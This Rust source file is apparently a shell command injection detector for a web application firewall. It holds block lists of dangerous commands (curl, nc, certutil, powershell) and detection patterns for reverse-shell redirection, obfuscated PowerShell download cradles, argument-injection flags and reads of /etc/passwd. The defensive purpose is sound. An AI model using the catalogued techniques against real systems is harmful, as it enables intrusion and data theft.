//! Shell command injection (POSIX sh, cmd.exe, PowerShell): real bounded
//! lexer (`lexer.rs`) with de-quoting, ANSI-C escapes, `$IFS` splitting,
//! empty-var splice normalization, brace expansion, and nested command
//! substitution, paired with a pipeline/command IR parser (`parser.rs`) and
//! structural semantic judger.

mod code_span;
mod lexer;
mod parser;
mod posix;

use crate::profile::{
    ByteClass, ByteProfile, contains_ci, find_byte, find_byte2, find_ci, has_local_telemetry_noise,
    head_tail_slices,
};
use crate::{Analyser, AnalysisOutcome, Finding, IncompleteInspection, Language, Tier};
use lexer::{MAX_SCAN_BYTES, RedirKind, SepKind, Word};
use parser::{CmdRelation, CommandNode};

const SHELL_SEP_MASK: u32 = ByteClass::Semicolon as u32
    | ByteClass::Pipe as u32
    | ByteClass::Amp as u32
    | ByteClass::Backtick as u32
    | ByteClass::Dollar as u32
    | ByteClass::Newline as u32
    | ByteClass::Gt as u32
    | ByteClass::Lt as u32;

/// Fast prefilter: shell injection needs a command separator, subshell marker,
/// brace expansion (`{cmd,arg}`), redirection, whitespace + flag/path char, or
/// a bare `/bin/...` absolute executable path.
pub fn maybe_matches(profile: &ByteProfile) -> bool {
    if profile.len < 3 {
        return false;
    }
    if profile.has_any(SHELL_SEP_MASK) {
        return true;
    }
    if profile.has(ByteClass::Brace)
        && profile.has_any(ByteClass::OpPunct as u32 | ByteClass::Paren as u32)
        && profile.has_alpha()
    {
        return true;
    }
    if profile.has(ByteClass::Paren)
        && profile.has_quote()
        && profile.has(ByteClass::Lower)
        && profile.len >= 16
    {
        return true;
    }
    if profile.has(ByteClass::Equals)
        && profile.has(ByteClass::OpPunct)
        && profile.has_alpha()
        && profile.len >= 12
    {
        return true;
    }
    profile.has_alpha()
        && ((profile.has(ByteClass::Space)
            && profile.has_any(
                ByteClass::Slash as u32 | ByteClass::Backslash as u32 | ByteClass::OpPunct as u32,
            ))
            || (profile.len >= 7 && profile.has(ByteClass::Slash)))
}

pub struct ShellAnalyser;

impl Analyser for ShellAnalyser {
    fn language(&self) -> Language {
        Language::Shell
    }

    fn maybe_matches(&self, profile: &ByteProfile) -> bool {
        maybe_matches(profile)
    }

    fn detect(&self, input: &[u8]) -> Option<Finding> {
        detect(input)
    }

    fn detect_with_profile(&self, input: &[u8], profile: &ByteProfile) -> Option<Finding> {
        detect_with_profile(input, profile)
    }

    fn inspect_with_profile(&self, input: &[u8], profile: &ByteProfile) -> AnalysisOutcome {
        inspect_with_profile(input, profile)
    }
}

/// High-confidence dangerous shell/system commands (lowercase basename).
fn is_dangerous_command(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        // Shells
        b"sh"
            | b"bash"
            | b"dash"
            | b"zsh"
            | b"ksh"
            | b"csh"
            | b"tcsh"
            | b"ash"
            | b"busybox"
            | b"cmd"
            | b"cmd.exe"
            | b"%comspec%"
            | b"powershell"
            | b"powershell.exe"
            | b"pwsh"
            // Network / exfil / fetchers
            | b"curl"
            | b"wget"
            | b"nc"
            | b"ncat"
            | b"netcat"
            | b"socat"
            | b"telnet"
            | b"ftp"
            | b"tftp"
            | b"scp"
            | b"sftp"
            | b"ssh"
            | b"rsync"
            | b"openssl"
            | b"tcpdump"
            | b"nmap"
            | b"nslookup"
            | b"dig"
            | b"ping"
            | b"mail"
            | b"sendmail"
            | b"certutil"
            | b"certutil.exe"
            | b"bitsadmin"
            | b"bitsadmin.exe"
            // Interpreters, build/cloud/container & execution helpers
            | b"python"
            | b"python2"
            | b"python3"
            | b"perl"
            | b"ruby"
            | b"php"
            | b"node"
            | b"lua"
            | b"awk"
            | b"gawk"
            | b"nawk"
            | b"gcc"
            | b"g++"
            | b"cc"
            | b"clang"
            | b"make"
            | b"git"
            | b"docker"
            | b"kubectl"
            | b"systemctl"
            | b"aws"
            | b"gcloud"
            | b"az"
            | b"xterm"
            | b"vim"
            | b"vi"
            | b"timeout"
            | b"stdbuf"
            | b"script"
            | b"expect"
            | b"nsenter"
            | b"chroot"
            | b"eval"
            | b"exec"
            | b"xargs"
            | b"nohup"
            | b"sudo"
            | b"doas"
            // Recon / file read / destructive / system
            | b"whoami"
            | b"uname"
            | b"cat"
            | b"tac"
            | b"nl"
            | b"xxd"
            | b"base64"
            | b"chmod"
            | b"chown"
            | b"rm"
            | b"dd"
            | b"cp"
            | b"mv"
            | b"touch"
            | b"tee"
            | b"tar"
            | b"grep"
            | b"sed"
            | b"rev"
            | b"strings"
            | b"mkfifo"
            | b"mknod"
            | b"crontab"
            | b"passwd"
            | b"useradd"
            | b"adduser"
            | b"usermod"
            | b"kill"
            | b"pkill"
            | b"netsh"
            | b"wmic"
            | b"reg"
            | b"reg.exe"
            | b"regsvr32"
            | b"regsvr32.exe"
            | b"sc"
            | b"rundll32"
            | b"rundll32.exe"
            | b"mshta"
            | b"mshta.exe"
            | b"cscript"
            | b"cscript.exe"
            | b"wscript"
            | b"wscript.exe"
            | b"iex"
            | b"iwr"
            | b"irm"
            | b"invoke-expression"
            | b"invoke-webrequest"
            | b"invoke-restmethod"
            | b"start-process"
            | b"get-childitem"
    )
}

/// Commands that are ambiguous bare words in English/HTTP parameters unless
/// accompanied by arguments, redirection, or subshell context (`id`, `ls`, etc.).
fn is_secondary_command(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        b"id"
            | b"ls"
            | b"ps"
            | b"env"
            | b"pwd"
            | b"dir"
            | b"echo"
            | b"printf"
            | b"sleep"
            | b"find"
            | b"head"
            | b"tail"
            | b"more"
            | b"less"
            | b"type"
            | b"hostname"
            | b"ifconfig"
            | b"ipconfig"
            | b"netstat"
            | b"net"
            | b"set"
            | b"export"
            | b"printenv"
            | b"history"
            | b"who"
            | b"w"
            | b"tr"
    )
}

/// Commands that collide with short tokens/English words when bare with zero
/// arguments and zero redirections (`|cat`, `;rm`, `;sh`, `;cp`, `;mv`, etc.).
fn requires_args_or_redir(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        b"cat"
            | b"tac"
            | b"nl"
            | b"xxd"
            | b"rm"
            | b"dd"
            | b"cp"
            | b"mv"
            | b"touch"
            | b"tee"
            | b"tar"
            | b"grep"
            | b"sed"
            | b"rev"
            | b"strings"
            | b"sh"
            | b"nc"
            | b"sc"
            | b"reg"
            | b"ssh"
            | b"ftp"
            | b"dig"
            | b"ping"
            | b"kill"
            | b"eval"
            | b"exec"
            | b"node"
            | b"php"
            | b"lua"
            | b"awk"
            | b"curl"
            | b"wget"
            | b"chmod"
            | b"chown"
            | b"echo"
            | b"printf"
            | b"sleep"
            | b"find"
            | b"head"
            | b"tail"
            | b"more"
            | b"less"
            | b"type"
            | b"net"
            | b"set"
            | b"export"
            | b"dir"
            | b"w"
            | b"who"
            | b"ps"
            | b"ls"
            | b"env"
            | b"vi"
            | b"vim"
            | b"cc"
            | b"gcc"
            | b"g++"
            | b"clang"
            | b"make"
            | b"git"
            | b"docker"
            | b"kubectl"
            | b"systemctl"
            | b"aws"
            | b"gcloud"
            | b"az"
            | b"xterm"
            | b"rsync"
            | b"openssl"
            | b"tcpdump"
            | b"nmap"
            | b"timeout"
            | b"stdbuf"
            | b"script"
            | b"expect"
            | b"mail"
            | b"sendmail"
            | b"nsenter"
            | b"chroot"
            | b"iwr"
            | b"irm"
            | b"start-process"
            | b"get-childitem"
    )
}

/// Windows commands whose case is insensitive on Windows hosts.
fn is_windows_command(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        b"cmd"
            | b"cmd.exe"
            | b"%comspec%"
            | b"powershell"
            | b"powershell.exe"
            | b"pwsh"
            | b"pwsh.exe"
            | b"certutil"
            | b"certutil.exe"
            | b"bitsadmin"
            | b"bitsadmin.exe"
            | b"netsh"
            | b"netsh.exe"
            | b"wmic"
            | b"wmic.exe"
            | b"reg"
            | b"reg.exe"
            | b"regsvr32"
            | b"regsvr32.exe"
            | b"sc"
            | b"sc.exe"
            | b"rundll32"
            | b"rundll32.exe"
            | b"mshta"
            | b"mshta.exe"
            | b"cscript"
            | b"cscript.exe"
            | b"wscript"
            | b"wscript.exe"
            | b"iex"
            | b"iwr"
            | b"irm"
            | b"invoke-expression"
            | b"invoke-webrequest"
            | b"invoke-restmethod"
            | b"start-process"
            | b"get-childitem"
            | b"whoami"
            | b"whoami.exe"
            | b"ipconfig"
            | b"ipconfig.exe"
            | b"dir"
            | b"type"
            | b"net"
            | b"net.exe"
    )
}

fn is_shell_interpreter(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        b"sh"
            | b"bash"
            | b"dash"
            | b"zsh"
            | b"ksh"
            | b"ash"
            | b"busybox"
            | b"cmd"
            | b"cmd.exe"
            | b"%comspec%"
            | b"powershell"
            | b"powershell.exe"
            | b"pwsh"
            | b"pwsh.exe"
    )
}

/// Canonicalize redundant POSIX slashes (`//bin/sh`, `/bin//whoami`) and `/./`
/// segments (`/bin/./id`) on the slow path only when present.
fn canonicalize_posix_cmd_path(raw: &[u8]) -> std::borrow::Cow<'_, [u8]> {
    let mut from = 0;
    let needed = loop {
        let Some(k) = find_byte(&raw[from..], b'/').map(|p| from + p) else {
            break false;
        };
        if raw.get(k + 1) == Some(&b'/') || raw[k + 1..].starts_with(b"./") {
            break true;
        }
        from = k + 1;
    };
    if !needed {
        return std::borrow::Cow::Borrowed(raw);
    }
    let mut out = Vec::with_capacity(raw.len());
    let mut i = 0usize;
    while i < raw.len() {
        if raw[i] == b'/' {
            if out.last() != Some(&b'/') {
                out.push(b'/');
            }
            i += 1;
            while i < raw.len() && raw[i] == b'/' {
                i += 1;
            }
            if i < raw.len() && raw[i] == b'.' && raw.get(i + 1) == Some(&b'/') {
                i += 2;
                while i < raw.len() && raw[i] == b'/' {
                    i += 1;
                }
            }
        } else {
            out.push(raw[i]);
            i += 1;
        }
    }
    std::borrow::Cow::Owned(out)
}

/// Utilities that exit with a usage error when given no operands (their
/// POSIX or manual-page synopsis has a required operand).
fn needs_operands(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        b"cp"
            | b"mv"
            | b"rm"
            | b"ln"
            | b"chmod"
            | b"chown"
            | b"chgrp"
            | b"mkdir"
            | b"rmdir"
            | b"touch"
            | b"tr"
            | b"sed"
            | b"grep"
            | b"egrep"
            | b"fgrep"
            | b"awk"
            | b"gawk"
            | b"nawk"
            | b"kill"
            | b"sleep"
            | b"wget"
            | b"curl"
            | b"nc"
            | b"ncat"
            | b"netcat"
            | b"ssh"
            | b"scp"
            | b"rsync"
            | b"ping"
            | b"telnet"
            | b"gcc"
            | b"g++"
            | b"cc"
            | b"clang"
            | b"tar"
            | b"timeout"
            | b"nohup"
            | b"chroot"
            | b"nsenter"
            | b"xterm"
    )
}

/// Extract `(is_abs_bin_path, is_rel_bin_path, basename_bytes)` from a command word.
fn split_command_path(raw: &[u8]) -> (bool, bool, std::borrow::Cow<'_, [u8]>) {
    // Every case below needs a separator (#171: most words have none).
    if find_byte2(raw, b'/', b'\\').is_none() {
        return (false, false, std::borrow::Cow::Borrowed(raw));
    }
    let canon = canonicalize_posix_cmd_path(raw);
    let path = canon.as_ref();
    const ABS_PREFIXES: &[&[u8]] = &[
        b"/bin/",
        b"/usr/bin/",
        b"/sbin/",
        b"/usr/sbin/",
        b"/usr/local/bin/",
    ];
    for p in ABS_PREFIXES.iter().filter(|_| path.first() == Some(&b'/')) {
        if path.len() > p.len() && path[..p.len()].eq_ignore_ascii_case(p) {
            return (
                true,
                false,
                match canon {
                    std::borrow::Cow::Borrowed(b) => std::borrow::Cow::Borrowed(&b[p.len()..]),
                    std::borrow::Cow::Owned(v) => std::borrow::Cow::Owned(v[p.len()..].to_vec()),
                },
            );
        }
    }
    const REL_PREFIXES: &[&[u8]] = &[b"bin/", b"usr/bin/", b"sbin/", b"usr/sbin/"];
    let rel = path
        .first()
        .is_some_and(|c| matches!(c | 0x20, b'b' | b'u' | b's'));
    for p in REL_PREFIXES.iter().filter(|_| rel) {
        if path.len() > p.len() && path[..p.len()].eq_ignore_ascii_case(p) {
            return (
                false,
                true,
                match canon {
                    std::borrow::Cow::Borrowed(b) => std::borrow::Cow::Borrowed(&b[p.len()..]),
                    std::borrow::Cow::Owned(v) => std::borrow::Cow::Owned(v[p.len()..].to_vec()),
                },
            );
        }
    }
    // Windows system path `C:\Windows\System32\cmd.exe`
    if let Some(pos) = raw.iter().rposition(|&b| b == b'\\' || b == b'/') {
        let dir = &raw[..=pos];
        let base = &raw[pos + 1..];
        let is_win_sys = contains_ci(dir, b"system32");
        if is_win_sys && !base.is_empty() {
            return (true, false, std::borrow::Cow::Borrowed(base));
        }
        // Other path with slash: not a known system binary directory unless glob-obfuscated.
        return (false, false, std::borrow::Cow::Borrowed(raw));
    }
    (false, false, std::borrow::Cow::Borrowed(raw))
}

/// Check if a word is a glob-obfuscated binary path like `/???/??t`, `/bin/c?t`, `/usr/bin/w*ami`.
fn is_glob_bin_path(w: &Word) -> bool {
    if !w.has_glob || !w.norm.starts_with(b"/") {
        return false;
    }
    let parts: Vec<&[u8]> = w
        .norm
        .split(|&b| b == b'/')
        .filter(|s| !s.is_empty())
        .collect();
    if parts.len() < 2 || parts.len() > 4 {
        return false;
    }
    // First component looks like `bin`, `usr`, `sbin`, or 3-4 wildcards (`???`, `????`).
    let dir0 = parts[0];
    let dir_ok = dir0 == b"bin"
        || dir0 == b"usr"
        || dir0 == b"sbin"
        || (dir0.len() >= 3
            && dir0.len() <= 5
            && dir0
                .iter()
                .all(|&b| matches!(b, b'?' | b'*') || b.is_ascii_lowercase()));
    let base = parts[parts.len() - 1];
    let base_ok = !base.is_empty()
        && base.len() <= 16
        && base
            .iter()
            .all(|&b| b.is_ascii_lowercase() || matches!(b, b'?' | b'*' | b'[' | b']' | b'-'));
    dir_ok && base_ok
}

/// Match a script file extension (`.php`, `.jsp`, `.sh`) at a true extension
/// boundary (end of target or followed by `?`, `#`, `/`, `;`, `&`, whitespace,
/// or quote), avoiding substring collisions like `.shopall`.
fn has_script_ext_ci(target: &[u8], ext: &[u8]) -> bool {
    if ext.is_empty() || target.len() < ext.len() {
        return false;
    }
    for (idx, w) in target.windows(ext.len()).enumerate() {
        if w.eq_ignore_ascii_case(ext) {
            let after = idx + ext.len();
            if after == target.len()
                || matches!(
                    target[after],
                    b'?' | b'#' | b'/' | b';' | b'&' | b'\'' | b'"' | b' ' | b'\t' | b'\r' | b'\n'
                )
            {
                return true;
            }
        }
    }
    false
}

/// Bash's network pseudo-devices (`/dev/tcp/host/port`).
fn is_net_device(word: &[u8]) -> bool {
    word.len() >= b"/dev/tcp/".len()
        && word.contains(&b'/')
        && (contains_ci(word, b"/dev/tcp/") || contains_ci(word, b"/dev/udp/"))
}

/// Sensitive local file/device targets valid for both command args and shell redirections.
fn is_sensitive_file_target(arg: &[u8]) -> bool {
    // Every target below has one of these bytes: most words have none.
    if arg.len() < b"win.ini".len() || !arg.iter().any(|&b| matches!(b, b'/' | b'.' | b':')) {
        return false;
    }
    contains_ci(arg, b"/etc/passwd")
        || contains_ci(arg, b"/etc/shadow")
        || contains_ci(arg, b"/etc/hosts")
        || contains_ci(arg, b"/etc/group")
        || contains_ci(arg, b"/proc/self/")
        || contains_ci(arg, b"/dev/tcp/")
        || contains_ci(arg, b"/dev/udp/")
        || contains_ci(arg, b"win.ini")
        || contains_ci(arg, b"boot.ini")
        || contains_ci(arg, b"c:\\windows")
        || contains_ci(arg, b"c:/windows")
}

fn is_sensitive_target(arg: &[u8]) -> bool {
    is_sensitive_file_target(arg) || contains_ci(arg, b"http://") || contains_ci(arg, b"https://")
}

/// Check if an argument looks structurally like random ciphertext/noise rather
/// than a real shell flag, path, identifier, or payload argument.
fn arg_is_ciphertext_noise(w: &[u8]) -> bool {
    let mut distinct_sym = 0u32;
    for &b in w {
        if b < 0x20 && !matches!(b, b'\t' | b'\r' | b'\n') {
            return true;
        }
        if b >= 0x7f {
            return true;
        }
        let bit = match b {
            b'!' => 0,
            b'@' => 1,
            b'#' => 2,
            b'%' => 3,
            b'^' => 4,
            b'*' => 5,
            b'~' => 6,
            b'[' => 7,
            b']' => 8,
            b'{' => 9,
            b'}' => 10,
            b'?' => 11,
            b':' => 12,
            b'<' => 13,
            b'>' => 14,
            b'`' => 15,
            _ => continue,
        };
        distinct_sym |= 1u32 << bit;
    }
    distinct_sym.count_ones() >= 5 || (w.len() >= 10 && distinct_sym.count_ones() >= 4)
}

/// Check if the leading arguments look like a plausible shell flag, path, drive, IP, or number
/// (used to validate ambiguous short commands like `dir c:/`, `sleep 10`, `cat /etc/passwd`).
fn has_plausible_shell_arg(args: &[Word<'_>]) -> bool {
    args.iter().take(2).any(|w| {
        let a: &[u8] = &w.norm;
        !a.is_empty()
            && !a.contains(&b'~')
            && !arg_is_ciphertext_noise(a)
            && (a.starts_with(b"-")
                || a.starts_with(b"/")
                || a.contains(&b'/')
                || a.contains(&b'\\')
                || (a.len() >= 2 && a[0].is_ascii_alphabetic() && a[1] == b':')
                || a.iter().all(u8::is_ascii_digit)
                || a.contains(&b'.')
                || a.starts_with(b"$"))
    })
}

/// Detect Markdown inline backtick code surrounded by natural-language prose
/// (e.g. ``Run `rm -rf node_modules && npm install` and try again.``), so
/// tutorial/ticket text is demoted from `High` to `Medium` (#166).
fn is_markdown_prose_backtick(slice: &[u8]) -> bool {
    let Some(open) = slice.iter().position(|&b| b == b'`') else {
        return false;
    };
    let Some(close) = slice.iter().rposition(|&b| b == b'`') else {
        return false;
    };
    if close <= open {
        return false;
    }
    let before = &slice[..open];
    let after = &slice[close + 1..];
    // Real command injection uses a shell separator outside the backticks or glues directly without spaces.
    if before.last().is_some_and(|&b| !b.is_ascii_whitespace()) {
        return false;
    }
    let outer_has_sep = before
        .iter()
        .chain(after.iter())
        .any(|&b| matches!(b, b';' | b'|' | b'&' | b'$' | b'>' | b'<'));
    if outer_has_sep {
        return false;
    }
    let count_alpha_words = |seg: &[u8]| -> usize {
        seg.split(|&b| b.is_ascii_whitespace())
            .filter(|w| {
                let mut s = *w;
                while let Some(&first) = s.first()
                    && matches!(first, b'.' | b',' | b':' | b'?' | b'!')
                {
                    s = &s[1..];
                }
                while let Some(&last) = s.last()
                    && matches!(last, b'.' | b',' | b':' | b'?' | b'!')
                {
                    s = &s[..s.len() - 1];
                }
                s.len() >= 2 && s.iter().all(u8::is_ascii_alphabetic)
            })
            .count()
    };
    let before_words = count_alpha_words(before);
    let after_words = count_alpha_words(after);
    (before_words >= 1 && after_words >= 2) || before_words >= 3
}

/// Detect CLI argument injection flags that execute code or write/exfiltrate
/// sensitive files without needing a shell command separator (#163):
/// `-oProxyCommand=...`, `--checkpoint-action=exec=...`, `--output=/etc/...`,
/// `--post-file=/etc/...`, `find -exec <cmd> ;`.
fn check_argument_injection(slice: &[u8], best: &mut Option<Finding>) {
    if contains_ci(slice, b"proxycommand=")
        || contains_ci(slice, b"--checkpoint-action=exec=")
        || contains_ci(slice, b"--checkpoint-action=exec ")
    {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.argument_injection",
                context: "arg_injection",
                span: 0..slice.len().min(128),
            },
        );
        return;
    }
    for flag in [
        b"--output=".as_slice(),
        b"--post-file=",
        b"--upload-file=",
        b"--config=",
    ] {
        if let Some(pos) = find_ci(slice, flag) {
            let target = &slice[pos + flag.len()..];
            if is_sensitive_file_target(target)
                || target.starts_with(b"/etc/")
                || target.starts_with(b"/var/www/")
                || target.starts_with(b"/root/")
            {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.argument_injection",
                        context: "arg_injection",
                        span: pos..slice.len().min(pos + 128),
                    },
                );
                return;
            }
        }
    }
    // `find ... -exec <cmd> ;` / `-exec <cmd> \;`
    if let Some(pos) = find_ci(slice, b"-exec ")
        && (pos == 0 || slice[pos - 1].is_ascii_whitespace())
    {
        let after = slice[pos + 6..].trim_ascii_start();
        let cmd_end = after
            .iter()
            .position(|&b| b.is_ascii_whitespace() || b == b';')
            .unwrap_or(after.len());
        let cmd = &after[..cmd_end];
        let has_term = after.contains(&b';') || contains_ci(after, b"\\;");
        if has_term && (is_dangerous_command(cmd) || is_secondary_command(cmd)) {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.argument_injection",
                    context: "arg_injection",
                    span: pos..slice.len().min(pos + 128),
                },
            );
        }
    }
}

fn update_best(best: &mut Option<Finding>, candidate: Finding) {
    if best.as_ref().is_none_or(|b| candidate.tier > b.tier) {
        *best = Some(candidate);
    }
}

/// Check obfuscated PowerShell cradles:
/// - Call-operator concatenation: `&('i'+'ex')`, `.('i'+'ex')`, `&("in"+"voke-expression")`
/// - Backtick-obfuscated `i`ex` / `p`o`w`e`r`s`h`e`l`l` with `-enc`/`-e`/`New-Object`/`DownloadString`
fn check_powershell_obfuscated_cradle(slice: &[u8], best: &mut Option<Finding>) -> bool {
    // 1. Call-operator concat `&('i'+'ex')` or `.('i'+'ex')`.
    for open in wafi_common::find::byte_iter(b'(', slice) {
        if open > 0 && matches!(slice[open - 1], b'&' | b'.') {
            let pos = open - 1;
            let rest = &slice[pos + 2..slice.len().min(pos + 64)];
            if let Some(close) = rest.iter().position(|&c| c == b')') {
                let inner = &rest[..close];
                if inner.contains(&b'+') {
                    let folded: Vec<u8> = inner
                        .iter()
                        .copied()
                        .filter(|&c| c.is_ascii_alphabetic() || c == b'-')
                        .map(|c| c.to_ascii_lowercase())
                        .collect();
                    if matches!(
                        folded.as_slice(),
                        b"iex" | b"invoke-expression" | b"powershell" | b"cmd" | b"whoami" | b"net"
                    ) {
                        update_best(
                            best,
                            Finding {
                                tier: Tier::High,
                                construct: "shell.powershell",
                                context: "powershell_concat",
                                span: pos..(pos + 2 + close + 1),
                            },
                        );
                        return true;
                    }
                }
            }
        }
    }

    // 2. Backtick-obfuscated PowerShell (`p`o`w`e`r`s`h`e`l`l -enc ...`, `i`ex (new-object ...)`).
    // Always inspect a bounded head window (and tail when long) so padding past 2 KiB
    // cannot disable backtick-stripping.
    if slice.contains(&b'`') {
        let text = slice.trim_ascii();
        let windows: &[&[u8]] = if text.len() <= 4096 {
            &[text]
        } else {
            &[&text[..4096], &text[text.len() - 2048..]]
        };
        for win in windows {
            if !win
                .windows(2)
                .any(|w| w[0] == b'`' && w[1].is_ascii_alphabetic())
            {
                continue;
            }
            let stripped: Vec<u8> = win.iter().copied().filter(|&c| c != b'`').collect();
            let has_ps_cmd = contains_ci(&stripped, b"powershell")
                || contains_ci(&stripped, b"invoke-expression")
                || contains_ci(&stripped, b"iex ")
                || contains_ci(&stripped, b"iex(");
            let has_ps_payload = contains_ci(&stripped, b"-enc")
                || contains_ci(&stripped, b"-encodedcommand")
                || contains_ci(&stripped, b"downloadstring")
                || contains_ci(&stripped, b"net.webclient")
                || contains_ci(&stripped, b"new-object")
                || contains_ci(&stripped, b"invoke-webrequest")
                || contains_ci(&stripped, b"iwr ")
                || contains_ci(&stripped, b"http://")
                || contains_ci(&stripped, b"https://");
            if has_ps_cmd && has_ps_payload {
                update_best(
                    best,
                    Finding {
                        tier: Tier::High,
                        construct: "shell.powershell",
                        context: "powershell_backtick",
                        span: 0..slice.len(),
                    },
                );
                return true;
            }
        }
    }
    false
}

/// Check Server-Side Includes (`<!--#exec cmd="..."-->`).
fn check_ssi_exec(input: &[u8], best: &mut Option<Finding>) {
    if let Some(pos) = find_ci(input, b"<!--#exec") {
        let rest = &input[pos + 9..];
        if contains_ci(rest, b"cmd=") || contains_ci(rest, b"cgi=") {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.ssi_exec",
                    context: "ssi",
                    span: pos..input.len(),
                },
            );
        }
    }
}

/// Check PowerShell download/execution cradles across the parsed command node.
fn check_powershell_node(node: &CommandNode, context: &'static str, best: &mut Option<Finding>) {
    let Some(cmd_word) = node.argv.first() else {
        return;
    };
    // The base name below is the end of the word: most end in none of these.
    const NAMES: [&[u8]; 6] = [
        b"powershell",
        b"powershell.exe",
        b"pwsh",
        b"pwsh.exe",
        b"iex",
        b"invoke-expression",
    ];
    if !NAMES.iter().any(|name| {
        cmd_word
            .norm
            .len()
            .checked_sub(name.len())
            .is_some_and(|at| cmd_word.norm[at..].eq_ignore_ascii_case(name))
    }) {
        return;
    }
    let (_, _, base) = split_command_path(&cmd_word.norm);
    if !matches!(base.len(), 3 | 4 | 8 | 10 | 14 | 17) {
        return;
    }
    let is_ps = base.eq_ignore_ascii_case(b"powershell")
        || base.eq_ignore_ascii_case(b"powershell.exe")
        || base.eq_ignore_ascii_case(b"pwsh")
        || base.eq_ignore_ascii_case(b"pwsh.exe");
    let is_iex = !is_ps
        && (base.eq_ignore_ascii_case(b"iex") || base.eq_ignore_ascii_case(b"invoke-expression"));

    if is_ps {
        let has_ps_flag = node.argv[1..].iter().any(|a| {
            let n: &[u8] = &a.norm;
            n.eq_ignore_ascii_case(b"-enc")
                || n.eq_ignore_ascii_case(b"-encodedcommand")
                || n.eq_ignore_ascii_case(b"-e")
                || n.eq_ignore_ascii_case(b"-ec")
                || n.eq_ignore_ascii_case(b"-c")
                || n.eq_ignore_ascii_case(b"-command")
                || n.eq_ignore_ascii_case(b"-nop")
                || n.eq_ignore_ascii_case(b"-noprofile")
                || n.eq_ignore_ascii_case(b"-w")
                || n.eq_ignore_ascii_case(b"-windowstyle")
                || n.eq_ignore_ascii_case(b"-exec")
                || n.eq_ignore_ascii_case(b"-executionpolicy")
                || contains_ci(n, b"downloadstring")
                || contains_ci(n, b"net.webclient")
                || contains_ci(n, b"iex")
        });
        if has_ps_flag || !matches!(node.relation, CmdRelation::Start) {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.powershell",
                    context,
                    span: node.span.clone(),
                },
            );
        }
        return;
    }

    if is_iex
        && node.argv.iter().any(|a| {
            contains_ci(&a.norm, b"webclient")
                || contains_ci(&a.norm, b"downloadstring")
                || contains_ci(&a.norm, b"new-object")
                || contains_ci(&a.norm, b"http://")
                || contains_ci(&a.norm, b"https://")
        })
    {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.powershell",
                context,
                span: node.span.clone(),
            },
        );
    }
}

/// Whether only blanks precede the command at `span` and it ends the value:
/// nothing but a separator or a comment follows it, or the value is short
/// (and no GraphQL `{` follows). Blanks around the value change neither.
fn is_leading_line_command(slice: &[u8], span: &std::ops::Range<usize>) -> bool {
    let blank_before = slice
        .get(..span.start)
        .is_some_and(|before| before.trim_ascii().is_empty());
    let rest = slice.get(span.end..).unwrap_or_default().trim_ascii_start();
    blank_before
        && (matches!(rest.first(), None | Some(b';' | b'|' | b'&' | b'#'))
            || (slice.trim_ascii().len() <= 32 && !slice.contains(&b'{')))
}

/// The commands a probe sends to see whether it runs: identity, listing,
/// processes, disks, network and environment.
fn is_probe_command(cmd: &[u8]) -> bool {
    matches!(
        cmd,
        b"id"
            | b"whoami"
            | b"uname"
            | b"ls"
            | b"ps"
            | b"df"
            | b"pwd"
            | b"hostname"
            | b"ifconfig"
            | b"ipconfig"
            | b"netstat"
            | b"env"
            | b"printenv"
    )
}

/// Whether the value ends with what is before `end`: only separators, blanks
/// or a comment follow.
fn ends_value(slice: &[u8], end: usize) -> bool {
    let rest = slice.get(end..).unwrap_or_default().trim_ascii_start();
    rest.first() == Some(&b'#')
        || rest
            .iter()
            .all(|&b| b.is_ascii_whitespace() || matches!(b, b';' | b'&' | b'|'))
}

/// Whether `<&` can take `word`: a descriptor, `-` or a variable. Any other
/// word is an error to the shell, so the command does not run.
fn is_dup_source(word: &[u8]) -> bool {
    match word {
        b"-" => true,
        [b'$', next, ..] => next.is_ascii_alphanumeric() || matches!(next, b'_' | b'{'),
        _ => !word.is_empty() && word.iter().all(u8::is_ascii_digit),
    }
}

/// Structurally judge one parsed [`CommandNode`].
fn judge_command(
    node: &CommandNode<'_>,
    slice: &[u8],
    context: &'static str,
    posix_view: &mut Option<(posix::PosixView, posix::PosixView)>,
    best: &mut Option<Finding>,
) {
    // Whether `sh` would run this node at all (`posix.rs`): its line parses
    // and the node starts where a simple command can start. For a
    // redirection only the line must parse: it acts whichever word the
    // shell takes as the command. A command inside a group opened after a
    // word (`notes (rev 3)`) runs only in PowerShell (`posix_only`: not a
    // command PowerShell can run, so not at all).
    let mut posix_runs = |redirection: bool, posix_only: bool| {
        let (sh, zsh) =
            posix_view.get_or_insert_with(|| (posix::view(slice, false), posix::view(slice, true)));
        let start = node.span.start;
        if redirection {
            sh.parses_at(start) || zsh.parses_at(start)
        } else {
            [&*sh, &*zsh]
                .into_iter()
                .any(|v| v.runs_command_at(start) && !(posix_only && v.in_word_group(start)))
        }
    };

    // 1. Reverse shell redirection (`/dev/tcp/...`, `/dev/udp/...`) in redirects or args.
    for r in &node.redirects {
        if is_net_device(&r.target.norm) {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.redirection",
                    context,
                    span: node.span.clone(),
                },
            );
            return;
        }
    }
    if node.argv.iter().any(|a| is_net_device(&a.norm)) {
        update_best(
            best,
            Finding {
                tier: Tier::High,
                construct: "shell.redirection",
                context,
                span: node.span.clone(),
            },
        );
        return;
    }

    // 2. Dangerous POSIX environment-override injection (`LD_PRELOAD=... cmd`, `BASH_ENV=... sh`, `IFS=... cmd`).
    // POSIX environment variables are strictly uppercase and only execute when a command follows (`!node.argv.is_empty()`),
    // so ordinary URL query params like `&env=prod` never match.
    if !node.env_assigns.is_empty()
        && !node.argv.is_empty()
        && !matches!(node.relation, CmdRelation::Start)
    {
        let has_danger_env = node.env_assigns.iter().any(|(k, _)| {
            matches!(
                k.as_ref(),
                b"LD_PRELOAD" | b"LD_LIBRARY_PATH" | b"BASH_ENV" | b"ENV" | b"IFS"
            )
        });
        if has_danger_env {
            update_best(
                best,
                Finding {
                    tier: Tier::High,
                    construct: "shell.command_chain",
                    context,
